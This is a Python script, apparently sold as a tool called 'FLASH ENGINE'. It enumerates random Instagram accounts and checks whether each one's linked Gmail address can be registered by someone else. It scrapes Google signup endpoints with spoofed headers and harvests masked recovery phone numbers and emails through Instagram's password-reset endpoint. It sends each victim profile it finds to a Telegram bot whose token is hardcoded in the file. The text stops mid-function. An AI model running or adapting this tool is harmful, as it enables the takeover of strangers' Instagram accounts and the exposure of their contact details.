import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
import httpx
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TL_FILE = os.environ.get("TL_FILE") or os.path.join(BASE_DIR, "tl.txt")
HITS_FILE = os.environ.get("HITS_FILE") or os.path.join(BASE_DIR, "hits.txt")

# Telegram config (Render env vars override; defaults baked in for non-interactive worker).
DEFAULT_TG_CHAT_ID = "6021047784"
DEFAULT_TG_BOT_TOKEN = "8520299784:AAG2RwP9VTRQAqdgO4rZQKupRzN0dspzZsQ"


def env_int(name, default, lo=1, hi=10000):
    try:
        v = int(str(os.environ.get(name, default)).strip())
    except Exception:
        v = int(default)
    return max(lo, min(hi, v))


EXPIRY_DATE = datetime(2027, 12, 13, 23, 59, 59)
if datetime.now() > EXPIRY_DATE:
    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[1;91m==================================================")
    print("  [X] TOOL EXPIRED!")
    print("  [X] Please contact the tool owner for a new version.")
    print("==================================================\033[0m")
    sys.exit()

MIN_FOLLOWERS = env_int("MIN_FOLLOWERS", 5, 0, 1000000)
THREADS = env_int("THREADS", 80, 1, 2000)

R = "\033[0m"
W = "\033[1;97m"
G = "\033[1;92m"
C = "\033[1;96m"
Y = "\033[1;93m"
M = "\033[1;95m"
B = "\033[1;94m"
RED = "\033[1;91m"
GRAY = "\033[38;5;240m"
CYAN = "\033[38;5;51m"
PURPLE = "\033[38;5;201m"
GREEN = "\033[38;5;46m"
ORANGE = "\033[38;5;208m"
PINK = "\033[38;5;213m"
GOLD = "\033[38;5;226m"
BRED = "\033[38;5;196m"
CB = "\033[1m"

BANNER = """
\033[38;5;213m
⠀⠀⠀⠠⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⠙⠢⡀⠀⠀⠀⠀⠀⠀⠤⡲⠫⣹⠀⠀
⢠⠀⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣣⠀⢌⢂⠀⠀⠀⣰⠎⠁⠀⠀⡌⠀⠀
⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡧⡀⠀⠹⣇⠀⣰⠃⠀⠀⠀⠘⠐⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡟⠀⠀⠀⠀⠀⠈⡘⡦⣀⠈⢶⠓⠂⠀⢀⣠⣖⡁⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢣⠀⠀⠀⢨⡀⠀⠀⠀⠀⢰⠹⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⠿⠀⠀⠀⠀⠀⠀⠳⣄⠀⡆⠘⢆⠀⠀⠀⢀⡆⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠛⠀⠀⠈⠙⠦⠴⠃⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡎⠒⠵⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⢇⠁⠈⢺⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠛⣿⠗⠂
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣏⠀⠀⠀⠐⣆⠀⠀⠀⠀⠀⠀⢀⣀⠀⠀⠀⠀⠀⠁⠀⠀
⠀⠀⠀⠀⠀⠀⠀⡤⠔⠺⢦⢀⠀⠀⢡⠀⠀⣀⠀⠀⠹⢡⠾⠁⠀⠀⠀⠀⠀⠀⣤
⠀⠀⠀⠀⠀⠀⠸⡁⠂⠒⠀⠉⠃⠀⣸⠤⠊⠀⢀⡴⠘⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠰⠆⠀⠀⠀⠀⢣⡀⠀⡀⢀⣀⡴⠃⢲⠒⠒⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠈⠛⠒⠒⢉⠌⢑⣊⠜⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⠀⠀⠀⠀⠀⠀⠺⠚⠁⠀⠀⠀⠀⠀⠀⠀⠀⣴⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢲⡿⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢹⡟⠓⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠈⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠁⠀⠀⠀⠀⠀⠀⠀⠀
\033[0m
"""

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def boot():
    clear_screen()
    print(BANNER)
    steps = [
        ("Initializing Neural Core", CYAN),
        ("Loading API Modules", PURPLE),
        ("Preparing Dual Engine", ORANGE),
        ("Engine Ready", GREEN),
    ]
    for step, color in steps:
        spin = ["◐", "◓", "◑", "◒"]
        for i in range(8):
            sys.stdout.write(f"\r  {color}{spin[i % 4]}{R} {W}{step}{R}   ")
            sys.stdout.flush()
            time.sleep(0.03)
        sys.stdout.write(f"\r  {GREEN}[OK]{R} {W}{step}{R}      \n")
        sys.stdout.flush()
    time.sleep(0.4)

boot()

print(CYAN + "  ╭─[" + W + " auto config " + CYAN + "]")
print(CYAN + "  ├─►" + W + " loading config...".ljust(50) + R, end="")
time.sleep(0.8)
print(" " + GREEN + "[OK]" + R)

print(CYAN + "  ├─►" + W + " auto starting engine...".ljust(50) + R, end="")
time.sleep(0.8)
print(" " + GREEN + "[OK]" + R)


hits = 0
good = 0
bad = 0
start_ts = time.time()
_display_lock = threading.Lock()
_file_lock = threading.Lock()

def format_uptime():
    sec = int(time.time() - start_ts)
    m, s = divmod(sec, 60)
    h, m = divmod(m, 60)
    return f"{h:02d}:{m:02d}:{s:02d}"

def display():
    with _display_lock:
        stats_line = (
            f"\r{CYAN}┃ {GOLD}✦ {W}{format_uptime()} "
            f"{CYAN}┃ {GREEN}✦ GOOD:{W}{good} "
            f"{CYAN}┃ {GOLD}✦ HITS:{W}{hits} "
            f"{CYAN}┃ {BRED}✦ BAD:{W}{bad} {CYAN}┃   "
        )
        sys.stdout.write(stats_line)
        sys.stdout.flush()

class GoogleEngine:
    def __init__(self):
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'
        self._tl_lock = threading.Lock()
        threading.Thread(target=self._refresh_token, daemon=True).start()

    def _generate_ua(self):
        return generate_user_agent()

    def _refresh_token(self):
        while True:
            try:
                n1 = ''.join(random.choice(self.yy) for _ in range(random.randrange(6, 9)))
                n2 = ''.join(random.choice(self.yy) for _ in range(random.randrange(3, 9)))
                host = ''.join(random.choice(self.yy) for _ in range(random.randrange(15, 30)))

                headers = {
                    "accept": "*/*",
                    "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                    "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                    "google-accounts-xsrf": "1",
                    "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "user-agent": self._generate_ua(),
                }

                res1 = requests.get(
                    'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
                    headers=headers, timeout=15
                )
                tok = re.search(
                    r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
                    res1.text
                )
                if tok:
                    tl = tok.group(2)
                    cookies = {'__Host-GAPS': host}
                    headers2 = {
                        'authority': 'accounts.google.com',
                        'accept': '*/*',
                        'accept-language': 'en-US,en;q=0.9',
                        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                        'google-accounts-xsrf': '1',
                        'origin': 'https://accounts.google.com',
                        'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                        'user-agent': self._generate_ua(),
                    }
                    data = {
                        'f.req': f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                        'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
                    }
                    response = requests.post(
                        'https://accounts.google.com/_/signup/validatepersonaldetails',
                        cookies=cookies,
                        headers=headers2,
                        data=data,
                        timeout=15
                    )
                    if '",null,"' in response.text:
                        tl = response.text.split('",null,"')[1].split('"')[0]
                    host = response.cookies.get('__Host-GAPS', host)
                    with self._tl_lock:
                        with open(TL_FILE, 'w', encoding='utf-8') as f:
                            f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except Exception:
                pass

            try:
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en',
                    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                    'origin': 'https://accounts.google.com',
                    'referer': 'https://accounts.google.com/',
                    'user-agent': self._generate_ua(),
                    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                    'x-same-domain': '1',
                    'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
                    'sec-ch-ua-mobile': '?0',
                    'sec-ch-ua-platform': '"Windows"',
                }
                params = {
                    'rpcids': 'NHJMOd',
                    'source-path': '/lifecycle/steps/signup/username',
                    'hl': 'en'
                }
                fake_email = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz1234567890.', k=random.randint(16, 26)))
                data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{fake_email}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D'
                response = requests.post(
                    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                    params=params, headers=headers, data=data, timeout=15
                )
                tl_match = re.search(r'"TL:([^"]+)"', response.text)
                if tl_match:
                    tl = tl_match.group(1)
                    host = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(15, 30)))
                    with self._tl_lock:
                        with open(TL_FILE, 'w', encoding='utf-8') as f:
                            f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except Exception:
                pass

            time.sleep(random.uniform(5, 15))

    def check_availability(self, email):
        if '@' in email:
            email = email.split('@')[0]

        for _ in range(3):
            try:
                with self._tl_lock:
                    with open(TL_FILE, 'r', encoding='utf-8') as f:
                        line = f.read().strip()
                if not line or '//' not in line:
                    time.sleep(2)
                    continue
                tl, host = line.split('//', 1)
            except Exception:
                time.sleep(2)
                continue

            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
                'user-agent': generate_user_agent(),
            }
            params = {'TL': tl}
            data = (
                f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F'
                f'&ddm=0&flowEntry=SignUp&service=mail&theme=mn'
                f'&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D'
                f'&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888'
                f'&cookiesDisabled=false'
                f'&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D'
                f'&gmscoreversion=undefined&flowName=GlifWebSignIn&'
            )

            try:
                response = requests.post(
                    'https://accounts.google.com/_/signup/usernameavailability',
                    params=params,
                    cookies=cookies,
                    headers=headers,
                    data=data,
                    timeout=10
                )
                txt = response.text or ""
                if '"gf.uar",1' in txt:
                    return 'good'
                if '"er",null,null,null,null,400' in txt or '"er",null,null,null,null,401' in txt or response.status_code == 401:
                    time.sleep(1)
                    continue
                return 'bad'
            except Exception:
                return 'bad'

        return 'bad'

class InstagramEngine:
    def __init__(self):
        self.session = requests.Session()
        self.csrf = None
        self.lsd = None
        self.doc_id = "26672929172408668"
        self.lock = threading.Lock()

    def _ensure_tokens(self):
        with self.lock:
            if self.csrf and self.lsd:
                return True
        try:
            headers = {
                'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
                'x-ig-app-id': "936619743392459",
                'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                'origin': "https://www.instagram.com",
                'referer': "https://www.instagram.com/",
            }
            response = self.session.get('https://www.instagram.com/', headers=headers, timeout=20)
            if response.status_code == 200:
                csrf = response.cookies.get('csrftoken', '')
                match = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', response.text)
                lsd = match.group(1) if match else None
                if csrf and lsd:
                    with self.lock:
                        self.csrf = csrf
                        self.lsd = lsd
                    return True
        except Exception:
            pass
        return False

    def _check_bloks(self, email):
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        device = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        family = str(uuid.uuid4())
        android = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        waterfall = str(uuid.uuid4())

        payload = {
            'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":"+ str(int(time.time())) +",\\\"aacjid\\\":\\\""+ str(uuid.uuid4()) +"\\\",\\\"aaccs\\\":\\\""+ secrets.token_urlsafe(32) +"\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\""+ email +"\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\""+ device +"\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\""+ str(uuid.uuid4()) +"\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\""+ android +"\",\"login_surface\":\"login_home\",\"waterfall_id\":\""+ waterfall +"\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\""+ family +"\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\""+ device +"\"}}",
            'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }
        headers = {
            'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
            'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
        }
        try:
            resp = requests.post(url, data=payload, headers=headers, timeout=20)
            return email.lower() in (resp.text or "").lower()
        except Exception:
            return False

    def _check_web_create(self, email):
        if not self._ensure_tokens():
            return False
        with self.lock:
            csrf = self.csrf
        url = "https://www.instagram.com/api/v1/web/accounts/web_create_ajax/attempt/"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-csrftoken': csrf,
            'x-ig-app-id': '936619743392459',
            'origin': 'https://www.instagram.com',
            'referer': 'https://www.instagram.com/accounts/emailsignup/'
        }
        cookies = {'csrftoken': csrf}
        username = 'testuser_' + str(random.randint(1000, 99999))
        data = {
            'email': email,
            'username': username,
            'first_name': 'Test',
            'password': 'Test@123456'
        }
        try:
            r = self.session.post(url, headers=headers, cookies=cookies, data=data, timeout=10)
            if r.status_code == 200:
                json_data = r.json()
                if 'email' in json_data.get('errors', {}):
                    return True
            return False
        except Exception:
            return False

    def check_email(self, email):
        if self._check_bloks(email):
            return True
        if self._check_web_create(email):
            return True
        return False

    def get_user_data(self, user_id):
        if not self._ensure_tokens():
            return None
        with self.lock:
            csrf, lsd = self.csrf, self.lsd
        url = "https://www.instagram.com/api/graphql"
        headers = {
            'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'x-ig-app-id': '936619743392459',
            'x-fb-lsd': lsd,
            'x-csrftoken': csrf,
            'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
            'sec-ch-ua-platform': '"Android"',
            'origin': 'https://www.instagram.com',
            'sec-fetch-site': 'same-origin'
        }
        cookies = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
        variables = {
            "enable_integrity_filters": True,
            "id": str(user_id),
            "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": False,
        }
        payload = {
            'lsd': lsd,
            'fb_api_caller_class': 'RelayModern',
            'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
            'variables': json.dumps(variables),
            'server_timestamps': 'true',
            'doc_id': self.doc_id,
        }
        try:
            response = self.session.post(url, headers=headers, data=payload, cookies=cookies, timeout=20)
            if response.status_code == 200:
                user = response.json().get('data', {}).get('user')
                if user and user.get('username'):
                    return user
        except Exception:
            pass
        return None

class ReportManager:
    def __init__(self):
        self.tg_token = None
        self.tg_chat = None

    def setup(self):
        chat_id = (os.environ.get("TG_CHAT_ID") or DEFAULT_TG_CHAT_ID).strip()
        bot_token = (os.environ.get("TG_BOT_TOKEN") or DEFAULT_TG_BOT_TOKEN).strip()
        masked = (bot_token.split(":", 1)[0] + ":****") if ":" in bot_token else "****"
        print(CYAN + "  ╭─[" + W + " telegram setup " + CYAN + "]")
        print(CYAN + "  ├─►" + W + f" chat id   : {chat_id}" + R)
        print(CYAN + "  ├─►" + W + f" bot token : {masked}" + R)
        print(CYAN + "  ╰─►" + W + " done" + R)
        if not chat_id or not bot_token:
            print(RED + "\n  [X] Chat ID and Bot Token are required!" + R)
            sys.exit(1)
        self.tg_chat = chat_id
        self.tg_token = bot_token

    def _send_telegram_with_retry(self, bot_token, target_chat, msg, retries=3, delay=2):
        if not bot_token or not target_chat:
            return False
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        payload = {"chat_id": target_chat, "text": msg, "parse_mode": "HTML"}
        session = requests.Session()
        for attempt in range(retries):
            try:
                r = session.post(url, json=payload, timeout=15)
                if r.status_code == 200:
                    return True
                print(f"{RED}  [!] telegram HTTP {r.status_code}: {(r.text or '')[:120]}{R}", flush=True)
                time.sleep(delay * (attempt + 1))
            except Exception as e:
                print(f"{RED}  [!] telegram send error: {str(e)[:100]}{R}", flush=True)
                time.sleep(delay * (attempt + 1))
        print(f"{RED}  [!] telegram send failed after {retries} tries{R}", flush=True)
        return False

    def send_telegram(self, msg):
        self._send_telegram_with_retry(self.tg_token, self.tg_chat, msg)

    def save_to_file(self, msg, filename=None):
        filename = filename or HITS_FILE
        with _file_lock:
            with open(filename, 'a', encoding='utf-8') as f:
                f.write(f'{msg}\n')

    def _get_monetization_status(self, data):
        followers = data.get('follower_count', 0)
        posts = data.get('media_count', 0)
        is_private = data.get('is_private', True)
        if followers >= 50 and posts >= 0 and not is_private:
            return "✅ Eligible"
        return "❌ Not Eligible"

    def _fetch_reset_contact(self, username):
        try:
            headers = {
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                "x-ig-app-id": "936619743392459",
                "x-requested-with": "XMLHttpRequest",
                "origin": "https://www.instagram.com",
                "referer": "https://www.instagram.com/accounts/password/reset/",
            }
            with httpx.Client(http2=True, headers=headers, timeout=10) as client:
                r = client.post(
                    "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                    data={"email_or_username": username}
                )
            if r.status_code == 200:
                data = r.json()
                if data.get("status") == "ok":
                    phone = (
                        data.get('sms_primary_masked_phone_number') or
                        data.get('phone_number') or
                        data.get('unmasked_phone_number')
                    )
                    mail_mask = data.get('obfuscated_email') or data.get('contact_point')
                    if phone and mail_mask:
                        return f"📞 {phone} | 📧 {mail_mask}"
                    if phone:
                        return f"📞 {phone}"
                    if mail_mask:
                        return f"📧 {mail_mask}"
            return "-"
        except Exception:
            return "-"

    def format_result(self, data):
        username = data.get('username', '')
        full_name = data.get('full_name', '')
        followers = data.get('follower_count') or 0
        following = data.get('following_count') or 0
        posts = data.get('media_count') or 0
        email = data.get('email', f"{username}@gmail.com")
        domain = email.split('@')[1] if '@' in email else 'gmail.com'
        bio = (data.get('biography') or '')[:50]
        pk = data.get('pk', 0)
        try:
            pk_int = int(pk)
            year_ranges = [
                (1, 5000000, 2010), (5000001, 17750000, 2011),
                (17750001, 279760000, 2012), (279760001, 900990000, 2013),
                (900990001, 1629010000, 2014), (1629010001, 2369359761, 2015),
                (2369359762, 4239516754, 2016), (4239516755, 6345108209, 2017),
                (6345108210, 10016232395, 2018), (10016232396, 27238602159, 2019),
                (27238602160, 43464475395, 2020), (43464475395, 50289297647, 2021),
                (50289297647, 57464707082, 2022), (57464707082, 63313426938, 2023),
                (63313426938, 70134323896, 2024), (70313426938, 78313496938, 2025),
            ]
            year = "2023+"
            for low, high, y in year_ranges:
                if low <= pk_int <= high:
                    year = str(y)
                    break
        except Exception:
            year = "Unknown"

        reset_mask = self._fetch_reset_contact(username)
        monetization = self._get_monetization_status(data)

        slip_rows = [
            ("✦ name", full_name or "-"),
            ("✦ user", f"@{username}"),
            ("✦ email", email),
            ("✦ domain", domain),
            ("✦ fol", f"{followers:,}"),
            ("✦ foll", f"{following:,}"),
            ("✦ posts", f"{posts}"),
            ("✦ year", year),
            ("✦ reset", reset_mask),
            ("✦ earn", monetization),
            ("✦ bio", bio if bio else "-"),
        ]

        console_lines = [
            f"{CYAN}╭─────────────────── ✦ F L A S H   H I T   S L I P ✦ ───────────────────╮{R}",
            f"{CYAN}│ {GOLD}✦ FLASH ENGINE  •  {PINK}✦ CLEAN GMAIL HIT ✦                     {CYAN}│{R}",
            f"{CYAN}├────────────────────────────────────────────────────────────┤{R}",
        ]
        for k, v in slip_rows:
            console_lines.append(
                f"{CYAN}│ {PINK}{k.ljust(11)} {GRAY}:{R} {W}{str(v)[:39].ljust(39)} {CYAN}│{R}"
            )
        console_lines.append(f"{CYAN}├────────────────────────────────────────────────────────────┤{R}")
        console_lines.append(
            f"{CYAN}│ {B}✦ https://instagram.com/{username[:31].ljust(31)} {CYAN}│{R}"
        )
        console_lines.append(
            f"{CYAN}│ {GOLD}✦ FLASH ENGINE  •  GMAIL AVAILABILITY CHECKER{' '.ljust(22)} {CYAN}│{R}"
        )
        console_lines.append(f"{CYAN}╰────────────────────── ✦ FLASH ENGINE ✦ ─────────────────────────╯{R}")
        console_msg = "\n".join(console_lines)

        telegram_msg = (
            f"✦ <b>FLASH HIT</b> ✦\n"
            f"✦ <b>Engine</b> : <i>FLASH</i>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"✦ <b>Name</b>  : <i>{full_name or '-'}</i>\n"
            f"✦ <b>User</b>  : <i>@{username}</i>\n"
            f"✦ <b>Email</b> : <code>{email}</code>\n"
            f"✦ <b>Fol</b>   : <i>{followers:,}</i> | <b>Posts</b>: <i>{posts}</i>\n"
            f"✦ <b>Year</b>  : <i>{year}</i>\n"
            f"✦ <b>Reset</b> : <i>{reset_mask}</i>\n"
            f"✦ <b>Earn</b>  : <i>{monetization}</i>\n"
            f"✦ <b>Bio</b>   : <i>{bio if bio else '-'}</i>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>FLASH ENGINE</b>\n"
            f"✦ <a href='https://instagram.com/{username}'>Open IG Profile</a>"
        )

        return console_msg, telegram_msg

reporter = ReportManager()
reporter.setup()
google = GoogleEngine()
insta = InstagramEngine()

def process_user():
    global hits, good, bad
    while True:
        try:
            user_id = random.randint(2500000000, 21254029834)
            user_data = insta.get_user_data(user_id)
            if not user_data:
                time.sleep(random.uniform(0.05, 0.15))
                continue

            username = user_data.get('username')
            if not username:
                continue

            followers = user_data.get('follower_count', 0)
            if followers < MIN_FOLLOWERS:
                time.sleep(random.uniform(0.02, 0.08))
                continue

            email = f"{username}@gmail.com"

            if insta.check_email(email):
                with _display_lock:
                    good += 1
                display()

                if google.check_availability(email) == 'good':
                    with _display_lock:
                        hits += 1
                    display()

                    profile = {
                        'username': username,
                        'email': email,
                        'full_name': user_data.get('full_name', ''),
                        'follower_count': followers,
                        'following_count': user_data.get('following_count') or 0,
                        'media_count': user_data.get('media_count') or 0,
                        'is_private': user_data.get('is_private', False),
                        'biography': user_data.get('biography', ''),
                        'pk': user_data.get('pk', ''),
                    }
                    console_msg, telegram_msg = reporter.format_result(profile)
                    print('\n' + console_msg)

                    plain_msg = re.sub(r'<[^>]+>', '', telegram_msg)
